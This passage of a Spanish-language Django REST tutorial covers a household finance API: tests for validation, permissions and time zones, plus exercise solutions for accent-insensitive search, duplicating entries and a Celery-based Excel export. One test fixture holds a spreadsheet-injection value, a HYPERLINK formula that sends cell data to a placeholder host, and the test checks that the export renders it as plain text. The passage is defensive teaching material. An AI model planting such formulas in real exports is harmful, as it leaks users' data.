    assert errores(r) == {"categoria": ["Ya hay un presupuesto de esta categoría para ese mes."]}
    otro = Presupuesto.objects.create(hogar=hogar, categoria=super_, mes=date(2026, 10, 1), importe=Decimal("5"))
    assert "categoria" in errores(c.patch(f"{url(hogar, 'presupuestos')}{otro.pk}/", {"categoria": comida.pk}))
    assert c.patch(f"{url(hogar, 'presupuestos')}{otro.pk}/", {"importe": "6"}).status_code == 200  # él mismo no cuenta


def test_nombre_de_cuenta_unico_en_el_hogar(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    CuentaFactory(hogar=HogarFactory(), nombre="Tarjeta")  # en otro hogar no choca
    c = cliente(roles["admin"])
    assert errores(c.post(url(hogar, "cuentas"), {"nombre": "Común"})) == {
        "nombre": ["Ya hay una cuenta con ese nombre."]
    }
    assert c.post(url(hogar, "cuentas"), {"nombre": "Tarjeta"}).status_code == 201
    assert c.patch(f"{url(hogar, 'cuentas')}{cuenta.pk}/", {"nombre": "Común"}).status_code == 200


def test_nombre_de_categoria_unico_en_su_nivel(cliente, escenario):
    hogar, roles, _, comida, _ = escenario
    c = cliente(roles["miembro"])
    assert errores(c.post(url(hogar, "categorias"), {"nombre": "Comida"})) == {
        "nombre": ["Ya hay una categoría con ese nombre en este nivel."]
    }
    assert "nombre" in errores(c.post(url(hogar, "categorias"), {"nombre": "Súper", "padre": comida.pk}))
    assert c.post(url(hogar, "categorias"), {"nombre": "Súper"}).status_code == 201  # en la raíz no hay otra


def test_color_de_categoria_en_formato_hexadecimal(cliente, escenario):
    hogar, roles, _, comida, _ = escenario
    c = cliente(roles["miembro"])
    r = c.post(url(hogar, "categorias"), {"nombre": "Ropa", "color": "rojo"})
    assert errores(r) == {"color": ["El color debe tener el formato #rrggbb."]}
    assert c.patch(f"{url(hogar, 'categorias')}{comida.pk}/", {"color": "#FF9800"}).status_code == 200


def test_borrar_una_cuenta_con_movimientos(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    MovimientoFactory(cuenta=cuenta)
    c = cliente(roles["admin"])
    r = c.delete(f"{url(hogar, 'cuentas')}{cuenta.pk}/")
    assert r.status_code == 409
    assert r.json()["type"] == "cuenta_con_movimientos" and r.json()["title"].startswith("La cuenta tiene movimientos")
    vacia = CuentaFactory(hogar=hogar, nombre="Vacía")
    assert c.delete(f"{url(hogar, 'cuentas')}{vacia.pk}/").status_code == 204


def test_borrar_un_hogar_con_movimientos(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    MovimientoFactory(cuenta=cuenta)
    # RESTRICT (y no PROTECT): la cuenta no se borra sola, pero sí con su hogar, que se lleva también sus movimientos
    assert cliente(roles["admin"]).delete(f"/api/v1/hogares/{hogar.pk}/").status_code == 204
    assert not Movimiento.objects.filter(hogar_id=hogar.pk).exists()


def test_jerarquia_de_categorias_de_dos_niveles(cliente, escenario):
    hogar, roles, _, comida, super_ = escenario
    ocio = CategoriaFactory(hogar=hogar, nombre="Ocio")
    c = cliente(roles["miembro"])
    cats = url(hogar, "categorias")
    assert errores(c.patch(f"{cats}{ocio.pk}/", {"padre": ocio.pk})) == {
        "padre": ["Una categoría no puede ser su propia madre."]
    }
    assert errores(c.patch(f"{cats}{comida.pk}/", {"padre": ocio.pk})) == {  # Ocio › Comida › Súper
        "padre": ["Una categoría con subcategorías no puede colgar de otra."]
    }
    assert errores(c.post(cats, {"nombre": "Fruta", "padre": super_.pk})) == {
        "padre": ["Solo se permiten dos niveles de categorías."]
    }
    assert c.patch(f"{cats}{super_.pk}/", {"padre": ocio.pk}).status_code == 200  # una hoja sí cambia de madre


def test_crear_un_presupuesto_devuelve_lo_gastado(cliente, escenario):
    hogar, roles, cuenta, comida, super_ = escenario
    MovimientoFactory(cuenta=cuenta, categoria=super_, fecha=date(2026, 10, 3), importe=Decimal("-25"))
    r = cliente(roles["admin"]).post(
        url(hogar, "presupuestos"), {"categoria": comida.pk, "mes": "2026-10-20", "importe": "100"}
    )
    assert r.status_code == 201
    assert (r.json()["mes"], r.json()["gastado"], r.json()["porcentaje"]) == ("2026-10-01", "-25.00", 25)
```

Y tres más, de reglas que no se ven en los *serializers*: quién borra una categoría, qué "hoy" vale para la fecha y el desempate del orden:

```python
# finanzas/tests/test_api.py (añadido)
def test_borrar_una_categoria_es_del_administrador_y_queda_en_la_auditoria(cliente, escenario):
    """Borrar una raíz borra sus hijas y sus presupuestos (CASCADE): como borrar un presupuesto, solo admin."""
    hogar, roles, _, comida, _ = escenario
    Presupuesto.objects.create(hogar=hogar, categoria=comida, mes=date(2026, 10, 1), importe=Decimal("300"))
    assert cliente(roles["miembro"]).delete(f"{url(hogar, 'categorias')}{comida.pk}/").status_code == 403
    assert Presupuesto.objects.filter(categoria=comida).exists()
    assert cliente(roles["admin"]).delete(f"{url(hogar, 'categorias')}{comida.pk}/").status_code == 204
    assert RegistroAuditoria.objects.filter(accion="borrar", object_id=str(comida.pk), usuario=roles["admin"]).exists()


def test_la_fecha_futura_es_la_del_hogar_y_no_la_del_servidor(cliente, escenario):
    """El 29 de octubre a las 23:30 en Madrid ya es 30 en Auckland: allí, un gasto del 30 no es futuro."""
    import time_machine

    hogar, roles, cuenta, *_ = escenario
    hogar.zona_horaria = "Pacific/Auckland"
    hogar.save()
    cuerpo = {"fecha": "2026-10-30", "importe": "-3", "concepto": "Café", "cuenta": cuenta.pk}
    with time_machine.travel("2026-10-29 22:30+00:00", tick=False):  # 23:30 en Madrid; 11:30 del 30 en Auckland
        assert cliente(roles["miembro"]).post(url(hogar), cuerpo).status_code == 201
        hogar.zona_horaria = "America/Mexico_City"  # allí aún es el 29 por la tarde: el 30 es futuro
        hogar.save()
        r = cliente(roles["miembro"]).post(url(hogar), cuerpo)
        assert r.status_code == 400 and "fecha" in r.json()["errors"]


def test_ordenar_por_importe_desempata_por_id(cliente, escenario):
    """Diez suscripciones de 13 €: sin desempate, con paginación por número, una saldría en dos páginas o en ninguna."""
    hogar, roles, cuenta, *_ = escenario
    ids = [MovimientoFactory(cuenta=cuenta, importe=Decimal("-13.00")).pk for _ in range(10)]
    r = cliente(roles["lector"]).get(url(hogar), {"ordering": "importe", "page_size": 4}).json()
    vistos = [m["id"] for m in r["results"]]
    assert vistos == sorted(ids, reverse=True)[:4]  # el desempate: -id, como el orden por defecto
```

```bash
uv run pytest -q
# … passed, 0 failed
uv run python manage.py spectacular --file schema.yml --validate --fail-on-warn     # sin errores ni avisos
```

> 🔎 **Comprobado:** el listado de movimientos hace **2 *queries*** (membresía + movimientos con sus relaciones y el conteo de adjuntos) tanto con 3 como con 33 movimientos; la *cursor pagination* no necesita `COUNT`.

---

## ✅ Resultado de la fase

API completa del dominio, segura por hogar y por rol, documentada y probada. Puedes explorarla en `http://localhost:8000/api/docs/` (Swagger) con el usuario del `seed`.

## 🏋️ Ejercicio

1. Añade búsqueda sin acentos con `UnaccentedSearchFilter` (la extensión ya está instalada desde el módulo 72) y un test que encuentre "Café" buscando "cafe".
2. Añade a `MovimientoViewSet` una acción `duplicar` (`POST …/{id}/duplicar/`) que cree una copia con fecha de hoy.
3. Exporta también a `.xlsx`: el archivo con `openpyxl` en una *task* de Celery, avisando al terminar (prepara el terreno para el módulo 76). Ojo: crear una tarea y un archivo es un efecto, así que no es un `GET`.
4. Escribe la matriz de *permissions* completa de cuentas y presupuestos.

<details>
<summary>Solución</summary>

**1. Búsqueda sin acentos.** Una línea en `MovimientoViewSet`. Cambia solo el *backend* de búsqueda de esta *view*; el resto sigue con los de `REST_FRAMEWORK`:

```python
from django_filters.rest_framework import DjangoFilterBackend
from rest_framework import filters

class MovimientoViewSet(DelHogarViewSet):
    filter_backends = [DjangoFilterBackend, filters.UnaccentedSearchFilter, OrdenConDesempate]
    search_fields = ["concepto", "comercio__nombre", "notas"]  # "cafe" encuentra "Café" (unaccent, módulo 37)
```

`UnaccentedSearchFilter` aplica `unaccent()` a ambos lados del `ILIKE`, así que necesita la extensión creada en la *migration* `0001` del módulo 72. Como `exportar` usa `filter_queryset`, el CSV también busca sin acentos sin tocar nada. Comprobado a la inversa: con `SearchFilter`, "cafe" y "Cafe" **no** encuentran "Café Central" (y "CAFÉ" sí, porque `ILIKE` ignora mayúsculas pero no tildes).

**2. `duplicar`.**

```python
    @extend_schema(request=None, responses={201: MovimientoSerializer})
    @action(detail=True, methods=["post"])
    @transaction.atomic  # la copia y su auditoría, juntas (como perform_create)
    def duplicar(self, request, *args, **kwargs):
        """Copia con fecha de hoy (en la zona del hogar): la compra de cada semana sin volver a teclearla."""
        original = self.get_object()  # del hogar de la URL: un id de otro hogar → 404
        copia = Movimiento.objects.create(
            hogar=self.hogar,
            cuenta=original.cuenta,
            fecha=timezone.localdate(timezone=ZoneInfo(self.hogar.zona_horaria)),
            importe=original.importe,
            concepto=original.concepto,
            comercio=original.comercio,
            categoria=original.categoria,
            etiquetas=list(original.etiquetas),
            notas=original.notas,
            # origen, huella, revisado: los valores por defecto. Una copia es MANUAL, no viene de un
            # extracto (con la huella del original chocaría con movimiento_huella_unica) y ya está revisada.
            creado_por=request.user,
        )
        registrar(copia, RegistroAuditoria.Accion.CREAR, request.user)
        return Response(self.get_serializer(self.get_queryset().get(pk=copia.pk)).data, status=status.HTTP_201_CREATED)
```

Hay que decidir **qué no se copia**, y es lo interesante del ejercicio. La `huella` haría chocar la copia con `movimiento_huella_unica` si el original vino de un extracto. Los adjuntos (el ticket) son del original. Y "hoy" es el del hogar: a las 00:30 en Madrid, UTC aún va por ayer. Es `POST`, así que `RolEnHogar` pide `miembro`: el lector recibe 403 sin escribir nada. En el proyecto de referencia, ese "hoy" es la función `dashboard.hoy(hogar)` del módulo 77.

**3. Excel en segundo plano (*background task*).** El problema de fondo: los *filters* llegan en la *request*, pero el *worker* no tiene *request*. La solución pasa al worker los parámetros (una lista por clave, porque `?cuenta=1&cuenta=2` es válido) y reconstruye allí el mismo filtrado.

`MovimientoFilter` necesita un constructor sin `request`, porque sus `queryset=_del_hogar(...)` leen la *view* de la *request*:

```python
# finanzas/api/filters.py — dentro de MovimientoFilter
    @classmethod
    def para_hogar(cls, datos, hogar, queryset):
        """Sin petición (tareas): las opciones de cuenta y categoría se limitan al hogar a mano."""
        filtro = cls(datos, queryset=queryset)
        filtro.filters["cuenta"].queryset = Cuenta.objects.filter(hogar=hogar)
        filtro.filters["categoria"].queryset = Categoria.objects.filter(hogar=hogar)
        return filtro
```

```python
# finanzas/exportacion.py
"""Exportación de movimientos a Excel, fuera de la petición (tarea de Celery)."""

import uuid
from io import BytesIO
from types import SimpleNamespace

from django.core.files.base import ContentFile
from django.core.files.storage import default_storage
from django.http import QueryDict
from openpyxl import Workbook
from openpyxl.cell import WriteOnlyCell
from openpyxl.styles import Font
from rest_framework.exceptions import ValidationError
from rest_framework.filters import UnaccentedSearchFilter

from core.hojas_de_calculo import parece_formula

CABECERA = ["Fecha", "Concepto", "Importe", "Cuenta", "Categoría", "Etiquetas"]
CAMPOS = ("fecha", "concepto", "importe", "cuenta__nombre", "categoria__nombre", "etiquetas")


def ruta(hogar_id: int, archivo: str) -> str:
    return f"exportaciones/{hogar_id}/{archivo}.xlsx"


def filtrar(hogar, params: dict[str, list[str]]):
    """Los mismos filtros y la misma búsqueda que el listado, pero sin petición HTTP (estamos en un worker)."""
    from .api.filters import MovimientoFilter
    from .api.views import MovimientoViewSet
    from .models import Movimiento

    datos = QueryDict(mutable=True)
    for clave, valores in params.items():
        datos.setlist(clave, valores)
    filtro = MovimientoFilter.para_hogar(datos, hogar, queryset=Movimiento.objects.filter(hogar=hogar))
    if not filtro.is_valid():
        raise ValidationError(filtro.errors)
    # SearchFilter solo usa request.query_params y view.search_fields: basta con imitarlos
    return UnaccentedSearchFilter().filter_queryset(SimpleNamespace(query_params=datos), filtro.qs, MovimientoViewSet)


def generar_xlsx(hogar, params: dict[str, list[str]]) -> str:
    """Escribe el .xlsx en el almacenamiento y devuelve su identificador (no adivinable)."""
    libro = Workbook(write_only=True)  # modo streaming: no guarda todas las celdas en memoria
    hoja = libro.create_sheet("Movimientos")
    hoja.freeze_panes = "A2"

    def celda(valor, **estilo):
        c = WriteOnlyCell(hoja, value=valor)
        for k, v in estilo.items():
            setattr(c, k, v)
        return c

    def texto(valor):
        # Texto de terceros: openpyxl guarda como fórmula una cadena que empieza por "=", así que el tipo va explícito
        # ("s": texto). Con quotePrefix, si alguien edita la celda en Excel, sigue siendo texto
        return celda(valor, data_type="s", quotePrefix=parece_formula(valor))

    hoja.append([celda(t, font=Font(bold=True)) for t in CABECERA])
    for fecha, concepto, importe, cuenta, categoria, etiquetas in (
        filtrar(hogar, params).values_list(*CAMPOS).iterator(chunk_size=2000)
    ):
        hoja.append(
            [
                celda(fecha, number_format="DD/MM/YYYY"),  # fecha de verdad, no texto: Excel puede ordenar y filtrar
                texto(concepto),
                celda(importe, number_format="#,##0.00"),  # Decimal → número
                texto(cuenta),
                texto(categoria or ""),
                texto(", ".join(etiquetas)),
            ]
        )
    salida = BytesIO()
    libro.save(salida)
    archivo = uuid.uuid4().hex
    default_storage.save(ruta(hogar.pk, archivo), ContentFile(salida.getvalue()))
    return archivo
```

```python
# finanzas/signals.py (añadir)
# Exportación a Excel terminada. Argumentos: hogar, usuario_id, archivo (identificador para descargarla).
exportacion_lista = Signal()
```

```python
# finanzas/tasks.py (créalo si aún no existe)
@shared_task(acks_late=True, ignore_result=True)
def exportar_movimientos_xlsx(hogar_id: int, usuario_id: int, params: dict[str, list[str]]) -> None:
    from hogares.models import Hogar

    from .exportacion import generar_xlsx
    from .models import Movimiento
    from .signals import exportacion_lista

    hogar = Hogar.objects.get(pk=hogar_id)
    archivo = generar_xlsx(hogar, params)
    exportacion_lista.send(sender=Movimiento, hogar=hogar, usuario_id=usuario_id, archivo=archivo)
```

En la *view*, una acción **`POST`** para pedirlo (con los filtros del listado en la URL) y otra para descargarlo. `POST` y no `GET …/exportar/?formato=xlsx`: un `GET` no debe tener efectos, y este encola una tarea y deja un archivo en el *bucket* (recargar la URL, o un *prefetch* del navegador, lo repetiría). Y lleva el *throttle* de las subidas: cualquier lector podría llenar la cola. El `GET` de `exportar/` se queda para el CSV:

```python
    roles_por_accion = {..., "exportar_xlsx": Membresia.Rol.LECTOR}  # un POST que solo lee

    def initial(self, request, *args, **kwargs):
        # Cada .xlsx es trabajo en la cola y un archivo en el bucket: con su límite, como las subidas
        self.throttle_scope = "subidas" if self.action == "exportar_xlsx" else None
        super().initial(request, *args, **kwargs)

    @extend_schema(
        request=None,
        responses={202: inline_serializer("ExportacionEncolada", {"estado": serializers.CharField()})},
    )
    @action(detail=False, methods=["post"], url_path="exportaciones")
    def exportar_xlsx(self, request, *args, **kwargs):
        """POST …/movimientos/exportaciones/?<los filtros del listado>: el .xlsx se genera en un worker y llega una
        notificación con el enlace. POST y no GET: tiene efecto (una tarea y un archivo), y lleva su throttle."""
        self.filter_queryset(self.get_queryset())  # valida los filtros YA: un 400 aquí, no un fallo en el worker
        params = dict(request.query_params.lists())
        hogar_id, usuario_id = self.hogar.pk, request.user.pk
        transaction.on_commit(lambda: exportar_movimientos_xlsx.delay(hogar_id, usuario_id, params))
        return Response({"estado": "generando"}, status=status.HTTP_202_ACCEPTED)

    @action(detail=False, methods=["get"], url_path=r"exportaciones/(?P<archivo>[0-9a-f]{32})")
    def descargar_exportacion(self, request, archivo, *args, **kwargs):
        """El enlace de la notificación. La ruta incluye el hogar: un id de otro hogar da 404."""
        ruta = exportacion.ruta(self.hogar.pk, archivo)
        if not default_storage.exists(ruta):
            raise Http404
        return FileResponse(
            default_storage.open(ruta, "rb"),
            as_attachment=True,
            filename=f"movimientos-{timezone.localdate():%Y-%m-%d}.xlsx",
            content_type="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
        )
```

Cuatro decisiones que conviene entender:

- **El texto, como texto.** openpyxl guarda como fórmula cualquier cadena que empiece por `=`: el concepto `=HYPERLINK(…)` del banco sería una fórmula en el Excel. En un `.xlsx` cada celda declara su tipo, así que aquí no hace falta el apóstrofo del CSV: `texto()` marca la celda como texto (`data_type="s"`) y, si parece una fórmula (`parece_formula`, de `core/hojas_de_calculo.py`), le añade `quotePrefix`, para que siga siendo texto si alguien la edita en Excel. El importe y la fecha siguen siendo número y fecha.
- **Se valida en la *request*, se ejecuta en el *worker*.** `filter_queryset` lanza el 400 de un *filter* inválido (una cuenta de otro hogar) antes de encolar. Si no, el usuario recibiría un 202 y nunca un archivo.
- **El identificador es un UUID aleatorio dentro de la carpeta del hogar.** No se adivina, y aunque se filtre no sirve desde otro hogar: la ruta la construye la *view* con `self.hogar`, no con lo que manda el cliente. La regex `[0-9a-f]{32}` cierra la puerta a `../`.
- **"Avisar al terminar" es una *signal***, no una llamada a las notificaciones. `finanzas` no sabe que existen. En el módulo 76 basta con un *receiver* más en `notificaciones/receivers.py` (y el tipo `EXPORTACION_LISTA` en `Notificacion.Tipo`, con su *migration*):

```python
@receiver(exportacion_lista, dispatch_uid="notif_exportacion_lista")
def al_terminar_exportacion(sender, hogar, usuario_id, archivo, **kwargs):
    notificar(
        get_user_model().objects.filter(pk=usuario_id, is_active=True),  # solo a quien la pidió
        tipo=T.EXPORTACION_LISTA,
        titulo=_("Tu exportación de %(hogar)s está lista"),
        contexto={"hogar": hogar.nombre, "archivo": archivo},  # el frontend descarga …/exportaciones/<archivo>/
        hogar=hogar,
        enlace=f"/hogares/{hogar.pk}/movimientos",
    )
```

> ⚠️ Estos archivos se acumulan. Bórralos con una *periodic task* (`exportaciones/*` con más de 24 h) o con una regla de ciclo de vida (*lifecycle rule*) del *bucket* en S3 (módulo 67). `openpyxl` va a las dependencias: `uv add openpyxl`.

**4. Matriz de *permissions*.** Un diccionario con lo esperado y dos `parametrize` cruzados: 4 roles × 4 métodos × 2 recursos = 32 casos que documentan quién puede hacer qué.

| Rol | `GET` | `POST` | `PATCH` | `DELETE` |
|---|---|---|---|---|
| `admin` | 200 | 201 | 200 | 204 |
| `miembro` | 200 | 403 | 403 | 403 |
| `lector` | 200 | 403 | 403 | 403 |
| ajeno | 404 | 404 | 404 | 404 |

Los de otro hogar ven un 404 en todo: el hogar no existe para ellos (módulo 36).

Tests de los cuatro ejercicios (`finanzas/tests/test_api_ejercicios.py`):

> Los tests del ejercicio 3 usan las notificaciones del módulo 76; hasta entonces, déjalos fuera (el resto pasa igual).

```python
# finanzas/tests/test_api_ejercicios.py
from datetime import date
from decimal import Decimal
from io import BytesIO

import pytest
from openpyxl import load_workbook

from conftest import CategoriaFactory, CuentaFactory, HogarFactory, MovimientoFactory
from finanzas.models import Movimiento, Presupuesto
from notificaciones.models import Notificacion

pytestmark = pytest.mark.django_db


@pytest.fixture
def escenario(hogar_con_roles):
    hogar, roles = hogar_con_roles
    cuenta = CuentaFactory(hogar=hogar, nombre="Común")
    return hogar, roles, cuenta, CategoriaFactory(hogar=hogar, nombre="Ocio")


def url(hogar, recurso="movimientos"):
    return f"/api/v1/hogares/{hogar.pk}/{recurso}/"


# ── 1. Búsqueda sin acentos ──
@pytest.mark.parametrize("busqueda", ["cafe", "CAFÉ", "Cafe"])
def test_buscar_sin_acentos(cliente, escenario, busqueda):
    hogar, roles, cuenta, _ = escenario
    MovimientoFactory(cuenta=cuenta, concepto="Café Central")
    MovimientoFactory(cuenta=cuenta, concepto="Panadería")
    r = cliente(roles["lector"]).get(url(hogar), {"search": busqueda})
    assert [m["concepto"] for m in r.json()["results"]] == ["Café Central"]


# ── 2. Duplicar ──
def test_duplicar_con_fecha_de_hoy(cliente, escenario):
    hogar, roles, cuenta, ocio = escenario
    original = MovimientoFactory(
        cuenta=cuenta, fecha=date(2026, 1, 3), categoria=ocio, etiquetas=["cine"], origen="extracto", huella="abc"
    )
    r = cliente(roles["miembro"]).post(f"{url(hogar)}{original.pk}/duplicar/")
    assert r.status_code == 201, r.json()
    copia = Movimiento.objects.get(pk=r.json()["id"])
    assert copia.pk != original.pk and copia.fecha == date.today()
    assert (copia.importe, copia.concepto, copia.categoria, copia.etiquetas) == (
        original.importe,
        original.concepto,
        ocio,
        ["cine"],
    )
    assert copia.origen == "manual" and copia.huella == "" and copia.creado_por == roles["miembro"]


@pytest.mark.parametrize("rol, esperado", [("lector", 403), ("ajeno", 404)])
def test_duplicar_permisos(cliente, escenario, rol, esperado):
    hogar, roles, cuenta, _ = escenario
    m = MovimientoFactory(cuenta=cuenta)
    assert cliente(roles[rol]).post(f"{url(hogar)}{m.pk}/duplicar/").status_code == esperado


def test_no_se_duplica_un_movimiento_de_otro_hogar(cliente, escenario):
    hogar, roles, _, _ = escenario
    ajeno = MovimientoFactory()  # otro hogar
    assert cliente(roles["admin"]).post(f"{url(hogar)}{ajeno.pk}/duplicar/").status_code == 404


# ── 3. Exportar a Excel en segundo plano ──
def test_exportar_xlsx(cliente, escenario, django_capture_on_commit_callbacks):
    hogar, roles, cuenta, _ = escenario
    MovimientoFactory(cuenta=cuenta, concepto="Café Central", importe=Decimal("-3.20"), fecha=date(2026, 3, 1))
    MovimientoFactory(cuenta=cuenta, concepto="Café nómina", importe=Decimal("100"))  # ingreso: fuera
    MovimientoFactory(cuenta=cuenta, concepto="Panadería", importe=Decimal("-1"))  # no coincide: fuera
    c = cliente(roles["lector"])

    with django_capture_on_commit_callbacks(execute=True):  # la tarea (eager) y la notificación
        r = c.post(f"{url(hogar)}exportaciones/?tipo=gasto&search=cafe")  # los filtros, los del listado
    assert r.status_code == 202 and r.json() == {"estado": "generando"}

    aviso = Notificacion.objects.get(usuario=roles["lector"], tipo="exportacion_lista")
    assert aviso.hogar == hogar and not Notificacion.objects.exclude(usuario=roles["lector"]).exists()

    r = c.get(f"{url(hogar)}exportaciones/{aviso.datos['archivo']}/")
    assert r.status_code == 200 and r["Content-Disposition"].startswith("attachment")
    hoja = load_workbook(BytesIO(b"".join(r.streaming_content))).active
    filas = list(hoja.iter_rows(values_only=True))
    assert filas[0][:3] == ("Fecha", "Concepto", "Importe")
    assert len(filas) == 2 and filas[1][1] == "Café Central"
    assert filas[1][2] == pytest.approx(-3.2) and filas[1][0].date() == date(2026, 3, 1)  # número y fecha reales

    # Otro hogar no puede descargarla aunque conozca el identificador
    otro = HogarFactory()
    from hogares.models import Membresia

    Membresia.objects.create(hogar=otro, usuario=roles["lector"], rol="admin")
    assert c.get(f"{url(otro)}exportaciones/{aviso.datos['archivo']}/").status_code == 404


def test_exportar_xlsx_sin_formulas(cliente, escenario, django_capture_on_commit_callbacks):
    """El concepto del banco "=HYPERLINK(…)" es una celda de texto, no una fórmula; el importe, un número."""
    hogar, roles, cuenta, _ = escenario
    concepto = '=HYPERLINK("https://ejemplo.test/?d="&A2;"Ver")'
    MovimientoFactory(cuenta=cuenta, concepto=concepto, importe=Decimal("-12.50"), etiquetas=["@casa"])
    c = cliente(roles["lector"])
    with django_capture_on_commit_callbacks(execute=True):
        c.post(f"{url(hogar)}exportaciones/")
    aviso = Notificacion.objects.get(usuario=roles["lector"], tipo="exportacion_lista")
    r = c.get(f"{url(hogar)}exportaciones/{aviso.datos['archivo']}/")
    concepto_, importe, *_, etiquetas = load_workbook(BytesIO(b"".join(r.streaming_content))).active[2][1:]
    assert (concepto_.value, concepto_.data_type, concepto_.quotePrefix) == (concepto, "s", True)
    assert (etiquetas.value, etiquetas.data_type) == ("@casa", "s")
    assert (importe.value, importe.data_type) == (-12.5, "n")


def test_exportar_valida_antes_de_encolar(cliente, escenario):
    hogar, roles, _, _ = escenario
    c = cliente(roles["lector"])
    cuenta_ajena = CuentaFactory()
    r = c.post(f"{url(hogar)}exportaciones/?cuenta={cuenta_ajena.pk}")
    assert r.status_code == 400  # no llega al worker


def test_exportar_xlsx_es_un_post_con_su_limite(cliente, escenario, monkeypatch):
    """Crea una tarea y un archivo: POST, no GET (recargar una URL no encola trabajo), y con el throttle de las
    subidas. El GET de exportar/ es solo el CSV."""
    from django.core.cache import cache
    from rest_framework.throttling import ScopedRateThrottle

    hogar, roles, _, _ = escenario
    c = cliente(roles["lector"])
    assert c.get(f"{url(hogar)}exportar/", {"formato": "xlsx"})["Content-Type"].startswith("text/csv")
    cache.clear()
    monkeypatch.setattr(
        ScopedRateThrottle, "THROTTLE_RATES", {**ScopedRateThrottle.THROTTLE_RATES, "subidas": "2/hour"}
    )
    codigos = [c.post(f"{url(hogar)}exportaciones/").status_code for _ in range(3)]
    assert codigos == [202, 202, 429]


# ── 4. Matriz de permisos de cuentas y presupuestos ──
ROLES = ["admin", "miembro", "lector", "ajeno"]
ESPERADO = {  # solo los administradores cambian cuentas y presupuestos; los demás miembros los ven
    "get": {"admin": 200, "miembro": 200, "lector": 200, "ajeno": 404},
    "post": {"admin": 201, "miembro": 403, "lector": 403, "ajeno": 404},
    "patch": {"admin": 200, "miembro": 403, "lector": 403, "ajeno": 404},
    "delete": {"admin": 204, "miembro": 403, "lector": 403, "ajeno": 404},
}


@pytest.mark.parametrize("metodo", ESPERADO)
@pytest.mark.parametrize("rol", ROLES)
def test_matriz_cuentas(cliente, escenario, rol, metodo):
    hogar, roles, _, _ = escenario
    c, base = cliente(roles[rol]), url(hogar, "cuentas")
    otra = CuentaFactory(hogar=hogar, nombre="Tarjeta")
    r = {
        "get": lambda: c.get(base),
        "post": lambda: c.post(base, {"nombre": "Nueva", "tipo": "efectivo"}),
        "patch": lambda: c.patch(f"{base}{otra.pk}/", {"nombre": "Visa"}),
        "delete": lambda: c.delete(f"{base}{otra.pk}/"),
    }[metodo]()
    assert r.status_code == ESPERADO[metodo][rol], getattr(r, "data", None)


@pytest.mark.parametrize("metodo", ESPERADO)
@pytest.mark.parametrize("rol", ROLES)
def test_matriz_presupuestos(cliente, escenario, rol, metodo):
    hogar, roles, _, ocio = escenario
    c, base = cliente(roles[rol]), url(hogar, "presupuestos")
    p = Presupuesto.objects.create(hogar=hogar, categoria=ocio, mes=date(2026, 1, 1), importe=Decimal("100"))
    r = {
        "get": lambda: c.get(base),
        "post": lambda: c.post(base, {"categoria": ocio.pk, "mes": "2026-02-01", "importe": "50"}),
        "patch": lambda: c.patch(f"{base}{p.pk}/", {"importe": "80"}),
        "delete": lambda: c.delete(f"{base}{p.pk}/"),
    }[metodo]()
    assert r.status_code == ESPERADO[metodo][rol], getattr(r, "data", None)
```

```console
$ uv run pytest finanzas/tests/test_api_ejercicios.py
42 passed
$ uv run python manage.py spectacular --file schema.yml --validate --fail-on-warn   # sin avisos
```

</details>
